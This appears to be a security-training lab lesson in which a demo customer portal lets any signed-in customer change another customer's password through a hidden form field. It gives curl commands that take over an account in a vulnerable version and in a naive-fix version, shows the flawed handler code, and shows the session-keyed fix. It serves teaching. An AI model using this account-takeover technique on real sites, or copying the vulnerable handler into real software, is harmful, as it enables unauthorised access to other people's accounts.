---
id: horizontal-password
category: A01
vulnerability: Privilege escalation
title: Changing another customer's password through a hidden field
target: portal
entry: login
modes: vulnerable, naive, fixed
order: 30
cwe: CWE-639
severity: 5
severity_reason: Any customer can set another customer's password and take the account over
guide-1-field: customer
guide-2-field: secret
guide-2-submit: default
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/Insecure_Direct_Object_Reference_Prevention_Cheat_Sheet.html
source: portal/src/variants/horizontal-password
---

## What

The Nordvik customer portal has an **Account** page where you change your password. The form looks
ordinary: a field for the new password and a button. What you don't see is a hidden field,
`customer`, that carries your own username. A developer added it "so the same handler serves the
back office", where staff change passwords for customers.

The server changes the password of **whoever that field names**. It never compares the field with
the signed-in customer. Hidden fields are hidden from the eye, not from the request: anyone can send
a different value, and so set the password of any other customer and sign in as them.

This is **horizontal privilege escalation**: a user acts on another user's account at the same level
of privilege. It's an insecure direct object reference on an action rather than a read, and an
account takeover is the worst kind.

## Demo

**1. Vulnerable.** Sign in to the portal in the Victim pane as Anna. The customer name:

```victim
anna.berg
```

and the password:

```victim
midsommar-pole-7
```

Open **Account**:

```victim-link
account/password
```

One visible field, the new password. The field you can't see is in the page's source. Look at it
from the attacker box: sign in as Anna and keep the session cookie,

```attacker-terminal
curl -s -c ~/portal.jar -o /dev/null -w '%{http_code} -> %{redirect_url}\n' -X POST http://portal:3000/v/horizontal-password/vulnerable/login -d customer=anna.berg -d secret=midsommar-pole-7
```

then fetch the page and show its hidden inputs:

```attacker-terminal
curl -s -b ~/portal.jar http://portal:3000/v/horizontal-password/vulnerable/account/password | grep -o '<input type="hidden"[^>]*>'
```

`name="customer" value="anna.berg"`. Send the form with Erik's username in that field and a password
you choose:

```attacker-terminal
curl -s -b ~/portal.jar -X POST http://portal:3000/v/horizontal-password/vulnerable/account/password -d customer=erik.lund -d secret=taken-over-1 | grep -o 'Your password has been changed\.'
```

"Your password has been changed." Not Anna's: Erik's. Sign in as him with the new password:

```attacker-terminal
curl -s -c ~/erik.jar -o /dev/null -w '%{http_code} -> %{redirect_url}\n' -X POST http://portal:3000/v/horizontal-password/vulnerable/login -d customer=erik.lund -d secret=taken-over-1
```

```attacker-terminal
curl -s -b ~/erik.jar http://portal:3000/v/horizontal-password/vulnerable/invoices | grep -o 'Welcome back, [^<]*'
```

"Welcome back, erik.lund". In the Victim pane, sign out and sign in as Erik with the password Anna
chose, and you're in his account. Erik himself is signed out everywhere: the portal ends every
session of a customer whose password changes, so he finds out only when his old password stops
working.

**2. Naive fix.** Switch to *Naive fix* (press `2`), sign in as Anna and open Account again. The
form now asks for the **current password** too: someone decided that a password change must prove
you know the old one. Sign in as Anna and send the same request as before, without it:

```attacker-terminal
curl -s -c ~/portal-naive.jar -o /dev/null -X POST http://portal:3000/v/horizontal-password/naive/login -d customer=anna.berg -d secret=midsommar-pole-7
```

```attacker-terminal
curl -s -b ~/portal-naive.jar -X POST http://portal:3000/v/horizontal-password/naive/account/password -d customer=erik.lund -d secret=taken-over-2 | grep -o 'Enter your current password\.'
```

"Enter your current password." Refused. Now send Erik's username with Anna's own current password,
which she knows:

```attacker-terminal
curl -s -b ~/portal-naive.jar -X POST http://portal:3000/v/horizontal-password/naive/account/password -d customer=erik.lund -d current=midsommar-pole-7 -d secret=taken-over-2 | grep -o 'Your password has been changed\.'
```

"Your password has been changed.": it changed Erik's password again. Sign in as him:

```attacker-terminal
curl -s -c ~/erik-naive.jar -o /dev/null -X POST http://portal:3000/v/horizontal-password/naive/login -d customer=erik.lund -d secret=taken-over-2
```

```attacker-terminal
curl -s -b ~/erik-naive.jar http://portal:3000/v/horizontal-password/naive/invoices | grep -o 'Welcome back, [^<]*'
```

"Welcome back, erik.lund": the check asked the right question about the wrong customer.

**3. Fixed.** Switch to *Fixed* (press `3`), sign in as Anna and send both requests again:

```attacker-terminal
curl -s -c ~/fixed.jar -o /dev/null -X POST http://portal:3000/v/horizontal-password/fixed/login -d customer=anna.berg -d secret=midsommar-pole-7
```

```attacker-terminal
curl -s -b ~/fixed.jar -X POST http://portal:3000/v/horizontal-password/fixed/account/password -d customer=erik.lund -d secret=taken-over-2 | grep -o 'Enter your current password\.'
```

```attacker-terminal
curl -s -b ~/fixed.jar -X POST http://portal:3000/v/horizontal-password/fixed/account/password -d customer=erik.lund -d current=midsommar-pole-7 -d secret=taken-over-2 | grep -o 'Your password has been changed\.'
```

Without `current`: "Enter your current password." With Anna's: "Your password has been changed.", but it
is **Anna's** password that changed, as she asked, and this request leaves Erik's password as it was.
The trace strip shows the update keyed on `id = $1` with customer 3, the session's; the `customer`
field isn't read at all.

Reset the customer portal to put Anna's password back: the next lessons sign in with it.

## Why

The vulnerable handler takes the account to change from the form:

```ts
const UPDATE_SQL = "UPDATE customers SET password_hash = crypt($2, gen_salt('bf', 8)) WHERE username = $1 RETURNING id";
```

```ts
(d, form) => setPassword(d, UPDATE_SQL, [form.customer, form.secret]),
```

`form.customer` is the hidden field: whatever the request says. The session knows exactly who is
signed in, and the handler never asks it.

The naive fix adds a current-password check, and checks it for the signed-in customer:

```ts
if (!(await currentMatches(d, user.username, form.current))) return { ok: false, message: PASSWORD_MESSAGES.wrongCurrent };
return setPassword(d, UPDATE_SQL, [form.customer, form.secret]);
```

The check proves that Anna knows Anna's password. The update then changes the password of
`form.customer`. Two lines, two different customers: the identity that is checked is not the
identity that is acted on.

## Fix

The fixed handler keeps the current-password check and takes the target from the session. The
`customer` field is not read at all, and the update is keyed on the session's customer id:

```ts
const UPDATE_SQL = "UPDATE customers SET password_hash = crypt($2, gen_salt('bf', 8)) WHERE id = $1 RETURNING id";
```

```ts
return setPassword(d, UPDATE_SQL, [user.id, form.secret]);
```

**The target of an action is the session's identity, never a request field.** If staff really need
to change a customer's password, that is a different action with its own route and its own check
(is this user staff?), not a field that every customer's form carries.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- Hidden fields, cookies, headers and JSON bodies are all request data: the client controls them.
- Take "who am I acting for?" from the server-side session, and key the write on it (`WHERE id =
  <session's id>`).
- A check only protects what it checks: verify the same identity you then act on.
- Re-authentication (the current password) is good, but it doesn't replace authorisation.
- Weakness: [CWE-639: Authorization Bypass Through User-Controlled Key](https://cwe.mitre.org/data/definitions/639.html).
- Further reading: the [OWASP Insecure Direct Object Reference Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Insecure_Direct_Object_Reference_Prevention_Cheat_Sheet.html).
